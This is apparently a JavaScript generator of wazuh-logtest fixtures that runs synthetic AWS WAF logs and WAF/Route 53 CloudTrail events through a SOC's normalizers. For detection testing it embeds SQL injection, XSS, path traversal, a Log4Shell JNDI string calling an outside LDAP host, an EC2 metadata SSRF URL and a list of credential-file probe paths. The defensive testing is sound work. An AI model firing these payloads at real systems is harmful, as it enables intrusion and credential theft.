// Genera los casos de wazuh-logtest de AWS WAF y de cambios WAF/Route 53 pasando registros sintéticos por el
// MISMO código del receptor (normalizeWaf de waf-logs-core.mjs y normalize de aws-events-core.mjs):
//   node wazuh/aws-events/tests/make-waf-cases.mjs
// → detections/aws-waf/attack-signals, detections/aws-waf/scan-waves y detections/aws/waf-dns-changes
//   (fixtures.jsonl + expected.txt). Cada caso de uso corre en su propia sesión de wazuh-logtest.
import fs from 'node:fs';
import path from 'node:path';
import { fileURLToPath } from 'node:url';
import { normalize } from '../receiver/aws-events-core.mjs';
import { normalizeWaf } from '../receiver/waf-logs-core.mjs';
import { ACCOUNT, NIGHT_MS, managedBlock, rateBlock, wafRecord } from './waf-samples.mjs';

const here = path.dirname(fileURLToPath(import.meta.url));
const repo = path.resolve(here, '../../..');
const META = {
  messageId: 'case',
  queue: 'qapaq-soc-dev-waf-logs',
  receivedAt: '2026-12-04T15:20:00.000Z',
};
const AUTHORIZED_SCANNER = '198.51.100.250'; // detections/lists/qapaq-authorized-scanners

function write(dir, cases) {
  const out = path.join(repo, dir);
  fs.writeFileSync(
    path.join(out, 'fixtures.jsonl'),
    cases.map(([line]) => JSON.stringify(line)).join('\n') + '\n',
  );
  fs.writeFileSync(path.join(out, 'expected.txt'), cases.map(([, want]) => want).join('\n') + '\n');
  console.log(`${dir}: ${cases.length} casos`);
}
const waf = (rec) => normalizeWaf(rec, META);
const crs = (ruleId, extra) =>
  managedBlock('AWSManagedRulesCommonRuleSet', ruleId, 'core-rule-set', extra);

// ---------------------------------------------------------------- attack-signals (una IP por caso: sin agregaciones)
let host = 10;
const ip = () => `203.0.113.${(host += 1)}`;
write('detections/aws-waf/attack-signals', [
  [waf(wafRecord({ ip: ip(), uri: '/app/qapaq-alerts' })), '0'],
  [
    waf(
      managedBlock('AWSManagedRulesSQLiRuleSet', 'SQLi_QUERYARGUMENTS', 'sql-database', {
        ip: ip(),
        uri: '/api/items',
        args: "id=1' OR '1'='1",
      }),
    ),
    '102201',
  ],
  [
    waf(
      crs('CrossSiteScripting_QUERYARGUMENTS', {
        ip: ip(),
        uri: '/search',
        args: 'q=%3Cscript%3Ealert(1)%3C/script%3E',
      }),
    ),
    '102202',
  ],
  [waf(crs('GenericLFI_URIPATH', { ip: ip(), uri: '/static/../../etc/passwd' })), '102203'],
  [
    waf(
      managedBlock('AWSManagedRulesKnownBadInputsRuleSet', 'Log4JRCE_HEADER', 'known-bad-inputs', {
        ip: ip(),
        ua: '${jndi:ldap://203.0.113.99/a}',
      }),
    ),
    '102204',
  ],
  [
    waf(
      crs('EC2MetaDataSSRF_QUERYARGUMENTS', {
        ip: ip(),
        uri: '/proxy',
        args: 'url=http://169.254.169.254/latest/meta-data/',
      }),
    ),
    '102205',
  ],
  // El Core rule set no trae SQLi: la inyección llega a la aplicación (patrón en la consulta).
  [
    waf(
      wafRecord({
        ip: ip(),
        uri: '/api/items',
        args: 'id=1%20UNION%20SELECT%20password%20FROM%20users--',
      }),
    ),
    '102206',
  ],
  // Regla en COUNT (contada, no bloqueada).
  [
    waf(
      wafRecord({
        ip: ip(),
        uri: '/search',
        args: 'q=%3Csvg%20onload%3Dalert(1)%3E',
        ruleGroupList: [
          {
            ruleGroupId: 'AWS#AWSManagedRulesCommonRuleSet',
            nonTerminatingMatchingRules: [
              { ruleId: 'CrossSiteScripting_QUERYARGUMENTS', action: 'COUNT' },
            ],
          },
        ],
        labels: ['awswaf:managed:aws:core-rule-set:CrossSiteScripting_QueryArguments'],
      }),
    ),
    '102206',
  ],
  [
    waf(wafRecord({ ip: ip(), uri: '/', ua: 'sqlmap/1.8.2#stable (https://sqlmap.org)' })),
    '102207',
  ],
  [waf(wafRecord({ ip: ip(), uri: '/.env' })), '102208'],
  [
    waf(
      managedBlock(
        'AWSManagedRulesAmazonIpReputationList',
        'AWSManagedIPReputationList',
        'amazon-ip-list',
        { ip: ip() },
      ),
    ),
    '102209',
  ],
  [waf(rateBlock({ ip: ip(), uri: '/api/auth/login', method: 'POST' })), '102210'],
  [
    waf(
      managedBlock(
        'AWSManagedRulesKnownBadInputsRuleSet',
        'Host_localhost_HEADER',
        'known-bad-inputs',
        { ip: ip() },
      ),
    ),
    '102211',
  ],
  // Falsos positivos: cuerpo grande del dashboard (SizeRestrictions_BODY en COUNT) y texto «select» legítimo.
  [
    waf(
      wafRecord({
        ip: ip(),
        method: 'POST',
        uri: '/api/saved_objects/_import',
        ruleGroupList: [
          {
            ruleGroupId: 'AWS#AWSManagedRulesCommonRuleSet',
            nonTerminatingMatchingRules: [{ ruleId: 'SizeRestrictions_BODY', action: 'COUNT' }],
          },
        ],
        labels: ['awswaf:managed:aws:core-rule-set:SizeRestrictions_Body'],
      }),
    ),
    '0',
  ],
  [
    waf(
      wafRecord({
        ip: ip(),
        uri: '/app/qapaq-alerts',
        args: 'q=select%20the%20latest%20from%20queue',
      }),
    ),
    '0',
  ],
  // Escáner autorizado: visible en 102212, nunca en las clases que agregan.
  [
    waf(
      managedBlock('AWSManagedRulesSQLiRuleSet', 'SQLi_QUERYARGUMENTS', 'sql-database', {
        ip: AUTHORIZED_SCANNER,
        uri: '/api/items',
        args: "id=1' OR '1'='1",
      }),
    ),
    '102212',
  ],
]);

// ---------------------------------------------------------------- scan-waves (agregaciones; una sesión)
const waves = [];
const repeat = (n, make, signal, final) => {
  for (let i = 1; i <= n; i += 1) waves.push([waf(make(i)), i === n ? final : signal]);
};
// A · campaña diurna: 5 SQLi bloqueadas de la misma IP en 10 min → 102220 en la 5.ª. Wazuh vacía el contador al
// disparar: la 6.ª vuelve a ser señal (102201) y la campaña se repite recién con otras 5 (medido con wazuh-logtest 4.14.8).
repeat(
  5,
  () =>
    managedBlock('AWSManagedRulesSQLiRuleSet', 'SQLi_QUERYARGUMENTS', 'sql-database', {
      ip: '203.0.113.20',
      args: "id=1' OR '1'='1",
    }),
  '102201',
  '102220',
);
waves.push([
  waf(
    managedBlock('AWSManagedRulesSQLiRuleSet', 'SQLi_BODY', 'sql-database', { ip: '203.0.113.20' }),
  ),
  '102201',
]);
// B · campaña nocturna (22:15 Lima): XSS → 102223.
repeat(
  5,
  () =>
    crs('CrossSiteScripting_QUERYARGUMENTS', {
      ip: '203.0.113.21',
      ts: NIGHT_MS,
      args: 'q=%3Cscript%3E',
    }),
  '102202',
  '102223',
);
// C · escaneo NOCTURNO de rutas sensibles: 15 sondeos en 2 min → 102222 (disparador de la contención).
const paths = [
  '/.env',
  '/.git/config',
  '/wp-login.php',
  '/phpmyadmin/',
  '/.aws/credentials',
  '/actuator/env',
  '/server-status',
  '/config.json',
  '/backup.zip',
  '/xmlrpc.php',
  '/.ssh/id_rsa',
  '/cgi-bin/luci',
  '/.env.bak',
  '/db.sql',
  '/wp-admin/',
];
repeat(
  15,
  (i) => wafRecord({ ip: '203.0.113.22', ts: NIGHT_MS, uri: paths[i - 1] }),
  '102208',
  '102222',
);
// D · el mismo escaneo de día → 102221.
repeat(15, (i) => wafRecord({ ip: '203.0.113.23', uri: paths[i - 1] }), '102208', '102221');
// E · límite de tasa activo: 10 bloqueos RATE_BASED → 102225.
repeat(
  10,
  () => rateBlock({ ip: '203.0.113.24', uri: '/api/auth/login', method: 'POST' }),
  '102210',
  '102225',
);
// F · una IP insistente: 20 bloqueos de reputación → 102224.
repeat(
  20,
  () =>
    managedBlock(
      'AWSManagedRulesAmazonIpReputationList',
      'AWSManagedIPReputationList',
      'amazon-ip-list',
      { ip: '203.0.113.25' },
    ),
  '102209',
  '102224',
);
// G · oleada distribuida contra otro host: 50 IPs distintas → 102226.
repeat(
  50,
  (i) =>
    managedBlock(
      'AWSManagedRulesKnownBadInputsRuleSet',
      'Host_localhost_HEADER',
      'known-bad-inputs',
      { ip: `192.0.2.${i}`, host: 'api.jappi.example' },
    ),
  '102211',
  '102226',
);
// H · escáner autorizado de noche: 15 sondeos → siempre 102212, nunca escaneo ni contención.
repeat(
  15,
  (i) => wafRecord({ ip: AUTHORIZED_SCANNER, ts: NIGHT_MS, uri: paths[i - 1] }),
  '102212',
  '102212',
);
write('detections/aws-waf/scan-waves', waves);

// ---------------------------------------------------------------- waf-dns-changes (CloudTrail vía EventBridge)
const SSO = (role, session) => ({
  type: 'AssumedRole',
  arn: `arn:aws:sts::${ACCOUNT}:assumed-role/${role}/${session}`,
  accountId: ACCOUNT,
  sessionContext: { sessionIssuer: { userName: role } },
});
const INTRUDER = SSO('AWSReservedSSO_SOC-Admin_x', 'intruso@example.test');
const TRUSTED = SSO('AWSReservedSSO_SOC-PowerUser_0000000000000000', 'soc@qapaq.pe');
let n = 0;
function api(source, eventName, { region = 'us-east-2', ui = INTRUDER, rp = {} } = {}) {
  n += 1;
  return normalize(
    {
      version: '0',
      id: `waf-dns-${n}`,
      'detail-type': 'AWS API Call via CloudTrail',
      source: `aws.${source.split('.')[0]}`,
      account: ACCOUNT,
      time: '2026-12-04T15:00:00Z',
      region,
      resources: [],
      detail: {
        eventVersion: '1.10',
        eventName,
        eventSource: source,
        eventType: 'AwsApiCall',
        readOnly: false,
        awsRegion: region,
        sourceIPAddress: '198.51.100.20',
        userAgent: 'aws-cli/2.x',
        userIdentity: ui,
        requestParameters: rp,
        recipientAccountId: ACCOUNT,
      },
    },
    {
      messageId: `waf-dns-${n}`,
      queue: 'qapaq-soc-dev-aws-events',
      receivedAt: '2026-12-04T15:00:05.000Z',
    },
  )[0];
}
const acl = {
  name: 'qapaq-soc-dev-alb',
  scope: 'REGIONAL',
  id: '0b1c2d3e-0000-4000-8000-000000000001',
};
const rrset = (type, name = 'app.jappi.net.pe.') => ({
  hostedZoneId: 'Z05007552H8995NQT8Q7C',
  changeBatch: {
    changes: [
      {
        action: 'UPSERT',
        resourceRecordSet: { name, type, tTL: 300, resourceRecords: [{ value: '203.0.113.200' }] },
      },
    ],
  },
});
const R53 = 'route53.amazonaws.com';
write('detections/aws/waf-dns-changes', [
  [api('wafv2.amazonaws.com', 'DeleteWebACL', { rp: acl }), '102240'],
  [
    api('wafv2.amazonaws.com', 'DeleteLoggingConfiguration', {
      rp: {
        resourceArn: 'arn:aws:wafv2:us-east-2:170817959217:regional/webacl/qapaq-soc-dev-alb/x',
      },
    }),
    '102240',
  ],
  [
    api('wafv2.amazonaws.com', 'UpdateIPSet', {
      rp: { name: 'qapaq-soc-dev-waf-blocklist', addresses: ['203.0.113.0/24'] },
    }),
    '102241',
  ],
  [api('wafv2.amazonaws.com', 'UpdateWebACL', { ui: TRUSTED, rp: acl }), '102242'],
  [
    api('wafv2.amazonaws.com', 'DisassociateWebACL', {
      ui: TRUSTED,
      rp: {
        resourceArn:
          'arn:aws:elasticloadbalancing:us-east-2:170817959217:loadbalancer/app/qapaq-soc-dev-alb/x',
      },
    }),
    '102243',
  ],
  [
    api(R53, 'DeleteHostedZone', { region: 'us-east-1', rp: { id: 'Z05007552H8995NQT8Q7C' } }),
    '102244',
  ],
  [
    api(R53, 'DisableHostedZoneDNSSEC', {
      region: 'us-east-1',
      rp: { hostedZoneId: 'Z05007552H8995NQT8Q7C' },
    }),
    '102244',
  ],
  [
    api('route53domains.amazonaws.com', 'UpdateDomainNameservers', {
      region: 'us-east-1',
      rp: { domainName: 'jappi.example' },
    }),
    '102244',
  ],
  [
    api(R53, 'ChangeResourceRecordSets', {
      region: 'us-east-1',
      rp: rrset('NS', 'secops.jappi.net.pe.'),
    }),
    '102245',
  ],
  [api(R53, 'ChangeResourceRecordSets', { region: 'us-east-1', rp: rrset('A') }), '102246'],
  [
    api(R53, 'ChangeResourceRecordSets', {
      region: 'us-east-1',
      ui: TRUSTED,
      rp: rrset('CNAME', '_acme.app.jappi.net.pe.'),
    }),
    '102247',
  ],
  [
    api(R53, 'CreateHostedZone', { region: 'us-east-1', rp: { name: 'secops.jappi.net.pe' } }),
    '102248',
  ],
  // Escritura del WAF sin regla específica (etiquetas): queda en la genérica del paquete AWS.
  [api('wafv2.amazonaws.com', 'TagResource', { rp: { resourceARN: 'x' } }), '101602'],
]);
